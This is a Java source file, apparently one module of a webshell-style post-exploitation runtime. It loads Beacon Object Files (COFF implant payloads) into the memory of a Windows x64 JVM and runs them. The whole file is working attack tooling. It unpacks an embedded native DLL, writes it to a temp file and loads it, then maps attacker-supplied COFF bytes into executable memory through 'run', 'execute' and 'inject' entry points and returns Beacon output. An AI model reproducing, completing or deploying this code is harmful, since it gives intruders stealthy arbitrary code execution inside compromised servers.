package zq7kx.modules;

import java.util.LinkedHashMap;
import java.util.Map;

/**
 * ws-next runtime module: x64 COFF / Beacon Object File (BOF) execution.
 *
 * The self-developed JNI helper (embedded gzip+base64) loads COFF objects into executable
 * memory, resolves imports against a minimal Beacon API + system DLLs, relocates and calls
 * the requested entry symbol (`go(char* args, int len)`), capturing BeaconOutput /
 * BeaconPrintf output.
 */
public class BofModule {

    private static final Object LOCK = new Object();
    private static boolean nativeTried = false;
    private static String nativeError = "";

    /*__NATIVE_DLL_B64_START__*/
    private static final String[] NATIVE_B64 = new String[] {
        "",
    };
    /*__NATIVE_DLL_B64_END__*/

    private static native Object[] getProcessArchNative();
    private static native Object[] inspectCoffNative(byte[] coff);
    private static native Object[] runCoffNative(byte[] coff, String functionName, byte[] args);

    private static boolean isWindowsX64() {
        String os = System.getProperty("os.name", "").toLowerCase();
        String arch = System.getProperty("os.arch", "").toLowerCase();
        return os.contains("windows") && (arch.equals("amd64") || arch.equals("x86_64"));
    }

    private static synchronized void ensureNative() {
        if (nativeTried) {
            if (nativeError.length() > 0) throw new IllegalStateException(nativeError);
            return;
        }
        nativeTried = true;
        try {
            if (!isWindowsX64()) {
                throw new IllegalStateException("native BOF helper requires Windows x64 JVM (current: "
                        + System.getProperty("os.name", "") + "/" + System.getProperty("os.arch", "") + ")");
            }
            byte[] dll = loadNativeAsset();
            java.io.File f = java.io.File.createTempFile("zq7kx_bof_", ".dll");
            f.deleteOnExit();
            java.io.FileOutputStream fos = new java.io.FileOutputStream(f);
            fos.write(dll);
            fos.close();
            System.load(f.getAbsolutePath());
        } catch (Throwable t) {
            nativeError = "native BOF helper load failed: " + t;
            throw new IllegalStateException(nativeError);
        }
    }

    private static byte[] loadNativeAsset() throws Exception {
        byte[] shared = zq7kx.WsRuntime.asset("lib64.dat");
        if (shared != null && shared.length > 0) {
            return shared;
        }
        String b64 = NATIVE_B64.length == 1 ? NATIVE_B64[0] : joinChunks();
        byte[] packed = zq7kx.Wb64.decode(b64);
        java.util.zip.GZIPInputStream gis = new java.util.zip.GZIPInputStream(
                new java.io.ByteArrayInputStream(packed));
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = gis.read(buf)) != -1) {
            if (n > 0) bos.write(buf, 0, n);
        }
        gis.close();
        return bos.toByteArray();
    }

    private static String joinChunks() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < NATIVE_B64.length; i++) sb.append(NATIVE_B64[i]);
        return sb.toString();
    }

    public Object info(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        boolean supported = isWindowsX64();
        out.put("success", Boolean.TRUE);
        out.put("module", "bof");
        out.put("typeName", "BofModule");
        out.put("processArch", System.getProperty("os.arch", ""));
        out.put("supports", new String[] {"info", "inspect", "run", "execute", "inject", "bof"});
        out.put("argFormats", new String[] {"argHex", "argBase64", "argText"});
        out.put("supported", Boolean.valueOf(supported));
        out.put("supportsLocalPayload", Boolean.TRUE);
        out.put("supportsBuiltinPayloads", Boolean.TRUE);
        out.put("beaconApi", "BeaconDataParse/Extract/Int/Short/Ptr, BeaconOutput/Printf, BeaconFormat*, BeaconIsAdmin");
        if (!supported) {
            out.put("reason", "native BOF helper requires Windows x64 JVM");
        }
        return out;
    }

    public Object inspect(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        byte[] coff = null;
        try {
            ensureNative();
            coff = parseCoffBytes(args);
            Object[] r = inspectCoffNative(coff);
            boolean ok = r != null && r.length > 0 && Boolean.TRUE.equals(r[0]);
            String info = r != null && r.length > 1 && r[1] != null
                    ? new String((byte[]) r[1], "UTF-8") : "";
            String err = r != null && r.length > 2 && r[2] != null ? (String) r[2] : "";
            out.put("success", Boolean.valueOf(ok));
            out.put("size", Integer.valueOf(coff.length));
            out.put("info", info);
            if (!ok) out.put("error", err.length() > 0 ? err : "inspect failed");
        } catch (Throwable t) {
            out.put("success", Boolean.FALSE);
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    public Object run(Map args) {
        return executeInternal(args);
    }

    public Object execute(Map args) {
        return executeInternal(args);
    }

    public Object inject(Map args) {
        return executeInternal(args);
    }

    public Object bof(Map args) {
        return executeInternal(args);
    }

    private Object executeInternal(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        String fnName = "go";
        try {
            ensureNative();
            byte[] coff = parseCoffBytes(args);
            fnName = strArg(args, new String[] {"functionName", "function", "entry"}, "go");
            if (fnName == null || fnName.trim().length() == 0) fnName = "go";
            fnName = fnName.trim();
            byte[] packedArgs = buildPackedArgs(args);
            Object[] r = runCoffNative(coff, fnName, packedArgs);
            boolean ok = r != null && r.length > 0 && Boolean.TRUE.equals(r[0]);
            byte[] output = r != null && r.length > 1 ? (byte[]) r[1] : null;
            String err = r != null && r.length > 2 && r[2] != null ? (String) r[2] : "";
            out.put("success", Boolean.valueOf(ok));
            out.put("functionName", fnName);
            out.put("coffSize", Integer.valueOf(coff.length));
            out.put("exitCode", Integer.valueOf(ok ? 0 : 1));
            if (output != null && output.length > 0) {
                out.put("output", new String(output, "UTF-8"));
                out.put("outputBase64", zq7kx.Wb64.encodeToString(output));
            } else {
                out.put("output", "");
            }
            if (!ok) {
                Map<String, Object> e = new LinkedHashMap<String, Object>();
                e.put("code", "BOF_ERROR");
                e.put("message", err.length() > 0 ? err : "BOF execution failed");
                out.put("error", e);
                out.put("message", e.get("message"));
            }
        } catch (Throwable t) {
            Map<String, Object> e = new LinkedHashMap<String, Object>();
            e.put("code", "BOF_ERROR");
            e.put("message", String.valueOf(t.getMessage()));
            out.put("success", Boolean.FALSE);
            out.put("functionName", fnName);
            out.put("exitCode", Integer.valueOf(1));
            out.put("error", e);
            out.put("message", e.get("message"));
        }
        return out;
    }

    private static byte[] parseCoffBytes(Map args) throws Exception {
        if (args == null) throw new IllegalArgumentException("coffBase64 is required");
        String[] b64Keys = {"coffBase64", "bofBase64", "bofBytes", "bytes", "dataBase64", "moduleBase64", "data", "dllBase64"};
        for (int i = 0; i < b64Keys.length; i++) {
            Object v = args.get(b64Keys[i]);
            if (v instanceof String && ((String) v).trim().length() > 0) {
                byte[] b = zq7kx.Wb64.decode(((String) v).replaceAll("\\s+", ""));
                if (b != null && b.length > 0) return b;
            }
        }
        throw new IllegalArgumentException("coffBase64 is required");
    }

    private static byte[] buildPackedArgs(Map args) throws Exception {
        if (args == null) return new byte[0];
        String hex = strArg(args, new String[] {"argHex", "argsHex"}, "");
        if (hex != null && hex.trim().length() > 0) return hexBytes(hex.trim());
        String b64 = strArg(args, new String[] {"argBase64", "argsBase64", "argBytes"}, "");
        if (b64 != null && b64.trim().length() > 0) {
            return zq7kx.Wb64.decode(b64.replaceAll("\\s+", ""));
        }
        String text = strArg(args, new String[] {"argText", "argsText", "args"}, "");
        if (text != null && text.length() > 0) {
            byte[] tb = text.getBytes("UTF-8");
            byte[] out = new byte[4 + tb.length];
            out[0] = (byte) (tb.length & 0xff);
            out[1] = (byte) ((tb.length >>> 8) & 0xff);
            out[2] = (byte) ((tb.length >>> 16) & 0xff);
            out[3] = (byte) ((tb.length >>> 24) & 0xff);
            System.arraycopy(tb, 0, out, 4, tb.length);
            return out;
        }
        return new byte[0];
    }

    private static byte[] hexBytes(String hex) {
        int n = hex.length() / 2;
        byte[] out = new byte[n];
        for (int i = 0; i < n; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) throw new IllegalArgumentException("invalid argHex");
            out[i] = (byte) ((hi << 4) | lo);
        }
        return out;
    }

    private static String strArg(Map args, String[] keys, String def) {
        if (args == null) return def;
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v != null) return String.valueOf(v);
        }
        return def;
    }
}
